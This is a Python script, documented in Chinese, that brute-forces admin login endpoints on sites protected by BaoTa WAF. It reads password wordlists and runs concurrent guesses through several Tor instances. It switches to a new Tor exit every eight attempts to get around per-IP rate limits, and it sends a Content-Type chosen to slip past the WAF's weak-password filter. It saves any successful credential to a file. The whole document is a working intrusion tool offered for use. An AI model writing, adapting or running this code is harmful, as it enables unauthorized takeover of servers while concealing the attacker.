#!/usr/bin/env python3
"""多实例 Tor + 每出口批量登录爆破（宝塔 WAF 站通用）。

前提：已起 N 个独立 Tor 实例（SocksPort 9060+i / ControlPort 9160+i /
CookieAuthentication 1 / 独立 DataDirectory），cookie 在 <DataDir>/control_auth_cookie。

用法：
  USERS=admin LISTS=/path/cn-top10000.txt START_PORT=9060 N=6 \
  DONE=/tmp/done.txt HIT=/tmp/hit.txt TARGET=http://IP/index.php/adminapi/auth/login \
  python3 multi_tor_login_brute.py

要点：
- 每个出口只打 8 发（实测应用层限速 8/IP/15min），随后立刻 NEWNYM；
- 8 发并发（同一出口）而不是串行，否则 Tor 延迟把速度拖到 0.2 发/秒；
- done 文件按 user|password 行 append，限速/超时的不记 done（会被重试）；
- 宝塔 WAF 弱口令规则按 Content-Type 解析：必须用 application/x-json，
  application/json 会被 403 拦掉（请求根本到不了应用层）。
"""
import json
import os
import queue
import socket
import threading
import time

import requests

TARGET = os.environ.get('TARGET', '')
if not TARGET:
    raise SystemExit('set TARGET to the login URL')
USERS = os.environ.get('USERS', 'admin').split(',')
LISTS = [x for x in os.environ.get('LISTS', '').split(',') if x]
START_PORT = int(os.environ.get('START_PORT', '9060'))
START_CTRL = int(os.environ.get('START_CTRL', '9160'))
N = int(os.environ.get('N', '6'))
DONE = os.environ.get('DONE', '/tmp/login_brute_done.txt')
HIT = os.environ.get('HIT', '/tmp/login_brute_hit.txt')
BATCH = int(os.environ.get('BATCH', '8'))
HDR = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0',
       'Content-Type': 'application/x-json'}


def newnym(ctrl, cookie_path):
    try:
        cookie = open(cookie_path, 'rb').read().hex()
        s = socket.create_connection(('127.0.0.1', ctrl), timeout=5)
        s.sendall(f'AUTHENTICATE {cookie}\r\nSIGNAL NEWNYM\r\nQUIT\r\n'.encode())
        time.sleep(0.2)
        s.recv(1024)
        s.close()
    except Exception:
        pass


pws = []
for f in LISTS:
    for line in open(f, encoding='utf-8', errors='replace'):
        p = line.strip()
        if 4 <= len(p) <= 32:
            pws.append(p)
pws = list(dict.fromkeys(pws))
done = set()
if os.path.exists(DONE):
    done = set(x for x in open(DONE).read().split('\n') if x)
jobs = queue.Queue()
for u in USERS:
    for p in pws:
        if f'{u}|{p}' not in done:
            jobs.put((u, p))
total = jobs.qsize()
print('jobs', total, flush=True)

lock = threading.Lock()
state = {'real': 0, 'limited': 0, 'hit': None}


def worker(wid):
    port = START_PORT + wid
    ctrl = START_CTRL + wid
    cookie = os.environ.get('TOR_DATA', '/tmp/torinst') + str(wid) + '/control_auth_cookie'
    px = {'http': f'socks5h://127.0.0.1:{port}', 'https': f'socks5h://127.0.0.1:{port}'}
    while state['hit'] is None:
        batch = []
        for _ in range(BATCH):
            try:
                batch.append(jobs.get_nowait())
            except queue.Empty:
                break
        if not batch:
            return
        newnym(ctrl, cookie)
        time.sleep(0.2)
        out = [None] * len(batch)

        def one(idx, u, p):
            try:
                r = requests.post(TARGET, data=json.dumps({'username': u, 'password': p}),
                                  headers=HDR, proxies=px, timeout=12)
                out[idx] = (u, p, r.text)
            except Exception:
                out[idx] = (u, p, None)

        ths = [threading.Thread(target=one, args=(i, u, p)) for i, (u, p) in enumerate(batch)]
        for t in ths:
            t.start()
        for t in ths:
            t.join()
        with lock:
            for item in out:
                if not item:
                    continue
                u, p, t = item
                if t is None:
                    continue
                if '"code":0' in t:
                    state['hit'] = (u, p)
                    open(HIT, 'w').write(f'{u}|{p}\n{t}')
                    print('*** HIT', u, p, t[:200], flush=True)
                    return
                if '频繁' in t:
                    state['limited'] += 1
                else:
                    state['real'] += 1
                    with open(DONE, 'a') as f:
                        f.write(f'{u}|{p}\n')
            if state['real'] and state['real'] % 100 < BATCH:
                print('real', state['real'], 'limited', state['limited'], 'q', jobs.qsize(), flush=True)


ths = [threading.Thread(target=worker, args=(i,), daemon=True) for i in range(N)]
for t in ths:
    t.start()
for t in ths:
    t.join()
print('DONE', state, 'remaining', jobs.qsize())
